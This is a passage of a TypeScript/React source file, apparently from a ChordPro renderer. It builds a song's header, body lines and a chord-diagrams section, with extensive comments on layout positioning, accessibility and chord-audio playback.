    fmt: emptyFormattingState(),
    savedFmt: null,
    bodySections: new Set(),
    activeSourceLine: options.activeSourceLine,
    caretRatio:
      effectiveCaretColumn !== undefined && effectiveCaretLineLength !== undefined
        ? // Clamp to 0..1 so a column that overruns the reported
          // line length (e.g. caret at end-of-line trailing
          // whitespace stripped by the AST) doesn't push the
          // marker past the right edge.
          Math.min(
            1,
            Math.max(0, effectiveCaretColumn / Math.max(1, effectiveCaretLineLength)),
          )
        : undefined,
    caretColumn: effectiveCaretColumn,
    caretLineLength: effectiveCaretLineLength,
    primaryKey: song.metadata.key,
    // `transposedKey` is the host-computed sounding key for the
    // song-primary written key. Only treat it as a real
    // sounding-key value when it actually differs from the
    // primary; otherwise downstream code can skip the dual
    // display.
    soundingKey:
      options.transposedKey && options.transposedKey !== song.metadata.key
        ? options.transposedKey
        : null,
    transposedKeyDirectives: options.transposedKeyDirectives ?? {},
    onChordReposition: options.onChordReposition,
    chordSelection: options.chordSelection,
    setChordSelection: options.setChordSelection,
    chordAudio: options.chordAudio ?? null,
    diagramsState: options.chordDiagrams ? resolveDiagramsState(song) : null,
    diagramDefines: options.chordDiagrams ? collectDefines(song) : undefined,
    chordDiagramsInstrument: options.chordDiagrams?.instrument,
    chordDiagramsOrientation: options.chordDiagrams?.orientation,
  };
  // Emit header first so metadata lands above the body even when
  // the source has metadata directives interleaved with lines.
  // Header uses a pre-walked formatting snapshot — only
  // directives that appear BEFORE the first lyric / section line
  // affect the header title (matches the Rust renderer's
  // behaviour where the title styling is fixed at file start).
  const headerFmt = computeHeaderFormattingState(song);
  // Collect 1-indexed source lines for each metadata directive so
  // the header renderer can map per-value spans back to the editor
  // caret position (#2466 active-line follow-up).
  const metadataLines = collectMetadataLines(song);
  const headerNodes = renderHeader(song.metadata, options, headerFmt, metadataLines);
  // Wrap title + subtitle + meta strip + tags in a single
  // `<header>` so the song's header content registers as a
  // landmark for screen readers. Skip the wrapper entirely
  // when there's nothing to emit (empty AST) to avoid an empty
  // `<header>` element in the output.
  if (headerNodes.length > 0) {
    ctx.out.push(
      <header key="song-header" className="song-header">
        {headerNodes}
      </header>,
    );
  }
  // Snapshot the head-of-song boundary BEFORE walking the body, so
  // a `{diagrams: top}` resolved further down can splice its
  // <section> in after the header but before the first body element.
  // `renderHeader` writes title / subtitle / meta strip into a
  // wrapping `<header>` element above, so ctx.out.length is exactly
  // the count of header wrappers (0 or 1) when the body walk
  // begins.
  const headEnd = ctx.out.length;
  song.lines.forEach((line, i) => renderLine(ctx, line, i + 1));
  // Final close: if the song ends inside an open section, flush
  // it so the user sees their lines instead of dropping them.
  flushSection(ctx, song.lines.length + 1);

  // Chord-diagrams section. Mirrors
  // `chordsketch-render-html`'s `<section class="chord-diagrams">`
  // emit, but each diagram is a `<ChordDiagram>` component
  // (which calls `chord_diagram_svg` from `@chordsketch/wasm`
  // internally) so the React surface gets per-cell loading /
  // error / not-found states for free.
  //
  // The state is resolved once over the entire song (visibility +
  // position + instrument), then a single `<section>` is emitted
  // at the position-appropriate boundary. Per spec, all four
  // position keywords (`bottom` default, `top`, `right`, `below`)
  // are recognised; the React walker maps them to the
  // `data-position` attribute and to either head- or tail-of-body
  // insertion. Concrete visual layout (column-on-the-right for
  // `right`, etc.) lives in `styles.css`.
  // `resolveDiagramsState` walks the lines once; capture it here so
  // the song-class modifier below shares the same state object
  // without re-walking.
  // Reuse the state already resolved onto `ctx` before the body walk so
  // the per-line chord-block renderer (inline / hover) and this
  // end-of-song grid share one state object.
  const diagramsState = ctx.diagramsState ?? null;
  // `right` requires a different DOM shape (two-column flex with
  // the body wrapped in a single flow container) so the diagram
  // column sits beside the body without forcing the body's line
  // rows to stretch to the section's full height. Track that
  // here so the rendering branch downstream can wrap the body.
  let rightSection: ReactNode = null;
  let bottomSection: ReactNode = null;
  // The end-of-song grid is the `section` mode (default). In the
  // `inline` / `hover` chordsketch modes the diagrams are
  // shown above the lyrics by the chord-block renderer instead, so the
  // grid is suppressed here.
  if (
    diagramsState?.visible &&
    diagramsState.mode === 'section' &&
    options.chordDiagrams
  ) {
    const chordDiagramsOpts = options.chordDiagrams;
    const names = collectChordNames(song);
    if (names.length > 0) {
      const instrument =
        diagramsState.instrument ?? chordDiagramsOpts.instrument ?? 'guitar';
      // Collect every `{define}` in the song so user-defined
      // voicings reach the wasm `lookup_diagram` call. Mirrors
      // the Rust HTML renderer's `song.fretted_defines()` path.
      const defines = collectDefines(song);
      const diagramsLabelId = 'cs-chord-diagrams-label';
      const section = (
        <section
          key="chord-diagrams"
          className="chord-diagrams"
          data-position={diagramsState.position}
          aria-labelledby={diagramsLabelId}
        >
          <h3 id={diagramsLabelId} className="section-label">
            Chord Diagrams
          </h3>
          <div className="chord-diagrams-grid">
            {names.map(({ name, rawName }) => (
              // Each diagram is a self-contained figure — the
              // rendered SVG includes the chord name as a label
              // glyph so a separate `<figcaption>` would visually
              // duplicate it. `<ChordDiagram>` itself sets
              // `role="img"` + `aria-label` on its wrapper
              // (see chord-diagram.tsx) so the figure exposes
              // an accessible name to screen readers.
              <figure key={name} className="chord-diagram-container">
                <ChordDiagram
                  chord={name}
                  instrument={instrument}
                  defines={defines}
                  orientation={chordDiagramsOpts.orientation}
                  // When chord-audio is on, each grid diagram is a play
                  // button (#2686, #2736) sounding the chord it depicts.
                  // The diagram is looked up by `name` (the display
                  // override) but auditioned by `rawName` — a `display=`
                  // label may not be a parseable chord — so the `play`
                  // closure always uses `rawName` regardless of the
                  // `chord` prop `<ChordDiagram>` passes. `playPitches`
                  // is forwarded directly: when the diagram voicing
                  // resolves (#2736), `<ChordDiagram>` calls it with the
                  // diagram's own pitches; when it doesn't (stale bundle /
                  // unparseable display label), the fallback `play`
                  // closure still sounds `rawName`.
                  chordAudio={
                    ctx.chordAudio?.enabled
                      ? {
                          enabled: true,
                          play: () => ctx.chordAudio?.play(rawName),
                          playPitches: ctx.chordAudio?.playPitches,
                        }
                      : null
                  }
                />
              </figure>
            ))}
          </div>
        </section>
      );
      if (diagramsState.position === 'top') {
        // Splice between the header (title / subtitle / meta
        // strip) and the song body. Per spec, `top` puts diagrams
        // in the page-top region; on the Web there is no
        // page-margin concept, so "between header and body" is
        // the natural analogue.
        ctx.out.splice(headEnd, 0, section);
      } else if (diagramsState.position === 'right') {
        // Hold the section out of the linear body — the wrapper
        // construction below will place it next to a flex sibling
        // that holds the body content. Keeping the section out of
        // `ctx.out` (rather than appending and then trying to
        // reshape via CSS Grid) avoids the row-stretching trap
        // where the section's tall height inflates the row the
        // first body element lives in.
        rightSection = section;
      } else if (diagramsState!.position === 'bottom') {
        // `bottom`: pinned to the bottom of the preview pane
        // (mimics PDF page-bottom layout). Tracked separately
        // from the body flow so the wrapper logic below can
        // make `.song__body` a single flex item alongside the
        // pinned diagrams section. Pushing into `ctx.out`
        // would mix body and diagrams in the same column and
        // defeat the bottom pin.
        bottomSection = section;
      } else {
        // `below`: natural block flow after the last lyric
        // line. `data-position="below"` on the section + the
        // `song--diagrams-below` modifier on the wrapper let
        // CSS distinguish it from `bottom` without separate
        // layout requirements.
        ctx.out.push(section);
      }
    }
  }

  // Position-aware wrapper class. The modifier lets CSS reach the
  // wrapper itself — `right` flips `.song` to a row-flex with the
  // body wrapped in `.song__body` (see below); the other
  // modifiers (`top` / `bottom` / `below`) only need the section
  // to carry `data-position` and the wrapper class.
  //
  // The `song--diagrams-${position}` modifier is meaningful ONLY when
  // the end-of-song diagram grid is actually emitted — i.e. `section`
  // mode (the grid is gated on `mode === 'section'` above). Every
  // `song--diagrams-{top,bottom,right,below}` rule in the stylesheet
  // exists to position that grid section (`-bottom` pins it with
  // `margin-top: auto` under a column-flex parent; `-right` lays it
  // out as a sticky two-column flex). In `inline` / `hover` mode there
  // is no grid and no wrapper sibling, so applying one of those four
  // would flip `.song` to `display: flex; flex-direction: column` with
  // a single child group — turning every body element (lines, sections,
  // and the top-level `{key}` / `{tempo}` `.meta-inline` chips) into an
  // independent flex-column item that stacks vertically / stretches to
  // full width. `position` defaults to `bottom`, so without this gate
  // an inline/hover song silently picks up `song--diagrams-bottom`.
  //
  // `song--diagrams-inline` is a separate, always-safe
  // modifier: it carries only the leading-gutter `padding-left` that
  // clears the first line's overhanging compact diagram (see
  // `.line--inline-diagrams .chord-block-inline-diagram`'s
  // `translateX(-50%)` in styles.css). Applying the gutter to the
  // `.song` root — instead of to each `.line--inline-diagrams`
  // individually — shifts EVERY body element (lyric lines, section
  // labels, comments) by the same amount, so they stay aligned with
  // each other. Scoping the padding per-line left `.section-label` /
  // `.comment` flush at the original margin while every `.line` shifted
  // right by the gutter, producing a jagged left edge on any song that
  // mixes lyric lines with section headers or comments under
  // `{diagrams: inline}`.
  const songClass = [
    'song',
    diagramsState?.visible && diagramsState.mode === 'section'
      ? `song--diagrams-${diagramsState.position}`
      : null,
    diagramsState?.visible && diagramsState.mode === 'inline'
      ? 'song--diagrams-inline'
      : null,
  ]
    .filter(Boolean)
    .join(' ');

  if (rightSection !== null) {
    // Right-column layout. `.song__body` is a single flex item
    // wrapping the entire body flow (header + lines + sections),
    // and `.chord-diagrams[data-position='right']` is the
    // sibling pinned to the right. The body element retains
    // normal block flow internally, so chord-line rows do not
    // get stretched by the diagrams column's intrinsic height.
    return (
      <article className={songClass}>
        <div className="song__body">{ctx.out}</div>
        {rightSection}
      </article>
    );
  }
  if (bottomSection !== null) {
    // `bottom` diagrams: `.song--diagrams-bottom` declares
    // `display: flex; flex-direction: column` so a
    // `margin-top: auto` on the diagrams section pushes it to
    // the bottom of a tall preview pane. Without the wrapper
    // every body element (lines, sections, meta-inline chips)
    // would become an independent flex column item — each
    // taking a full row of the article — and consecutive
    // `{key}` / `{tempo}` / `{time}` chips that should flow
    // inline would stack vertically instead. Wrap the body so
    // the flex columnification only touches two children: the
    // body wrapper + the diagrams section. Inside the wrapper,
    // chips flow inline normally.
    return (
      <article className={songClass}>
        <div className="song__body">{ctx.out}</div>
        {bottomSection}
      </article>
    );
  }
  // `<article>` is the semantic root for a self-contained song —
  // a single ChordPro document is a "composition complete in
  // itself", which is the HTML5 article definition. Carries the
  // existing `.song` class so consumer CSS keyed on `.song`
  // still hits.
  return <article className={songClass}>{ctx.out}</article>;
}
